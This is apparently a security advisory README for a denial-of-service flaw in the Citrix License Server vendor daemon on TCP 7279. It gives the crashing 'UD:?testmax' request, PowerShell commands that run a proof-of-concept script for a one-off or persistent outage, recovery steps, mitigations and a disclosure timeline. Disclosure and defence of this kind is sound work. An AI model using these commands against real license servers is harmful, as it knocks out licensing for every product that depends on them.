# Citrix License Server `?testmax` DoS

An unauthenticated request to the Citrix Licensing vendor daemon (`CITRIX.exe`, TCP **7279**) crashes it.
Repeating the request keeps licensing down until the `Citrix Licensing` service is restarted.

> **Authorized testing only.** Do not run this against a production or third-party License Server. The default
> mode is deliberately persistent and can interrupt license checkout for every Citrix product using the server.

| | |
|---|---|
| **Affected** | Citrix License Server for Windows before **11.17.2.0 Build 57100** |
| **Fixed in** | **11.17.2.0 Build 57100**, released **2026-12-08** |
| **Reported** | **2026-11-05** |
| **Public** | 2026-12-11 |
| **Severity** | **7.5 High** — `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` (requires TCP/7279 access) |
| **CWE** | CWE-787 / CWE-400 |
| **CVE** | None assigned as of 2026-12-11 |
| **Credit** | Christoph Kolbicz — no vendor acknowledgment or credit |

## What happens

1. The vendor daemon accepts an unauthenticated `UD:?testmax <Count>` request.
2. A large count causes an unbounded write in `vdxudlic.dll`; `CITRIX.exe` crashes.
3. One request is a transient crash. Repeated requests exhaust `lmgrd`'s vendor-daemon restart budget, leaving
   TCP/7279 down until the service is restarted.
4. Impact is **denial of service**. No code execution was demonstrated.

Only Windows was tested. Linux/other License Server platforms are not claimed affected.

## PoC

Requires Windows PowerShell 5.1+ and network access to TCP/7279. No Citrix binaries needed.

```powershell
# one transient trigger
powershell.exe -NoProfile -ExecutionPolicy Bypass `
  -File .\poc\citrix_testmax_dos.ps1 `
  -Target 10.0.0.10 -Repeat 1 -Acknowledge

# persistent outage (default: 15 triggers, 1.5 s apart)
powershell.exe -NoProfile -ExecutionPolicy Bypass `
  -File .\poc\citrix_testmax_dos.ps1 `
  -Target 10.0.0.10 -Acknowledge
```

`-Acknowledge` is required; without it the script exits with code 3 and sends nothing.

On the License Server, recover with:

```powershell
Restart-Service "Citrix Licensing"
Get-NetTCPConnection -LocalPort 7279 -ErrorAction SilentlyContinue
```

## Fix and mitigation

- **Upgrade** to **11.17.2.0 Build 57100** or later.
- **Restrict TCP/7279** (and TCP/27000) to trusted license clients; do not expose it to the Internet.
- **Monitor** `CITRIX.exe` crashes, the `Citrix Licensing` service, and port 7279.
- Restart the service if 7279 is left down.

## Timeline

| Date | Event |
|---|---|
| 2026-11-02 | PoC prepared/tested |
| 2026-11-05 | Reported to Citrix |
| 2026-12-08 | Fixed in 11.17.2.0 Build 57100 |
| 2026-12-11 | Public advisory; no vendor acknowledgment or credit |

No CVE was assigned as of publication.

## More detail

- [Technical details](docs/technical-details.md) — frames, root cause, limitations
- [Detection and mitigation](docs/detection-and-mitigation.md) — commands and firewall guidance
- [Disclosure](docs/disclosure.md) — report/fix dates, credit, CVE status
- [PoC usage](poc/README.md)

## License

MIT. See [LICENSE](LICENSE). This is an independent advisory, not a Citrix publication.
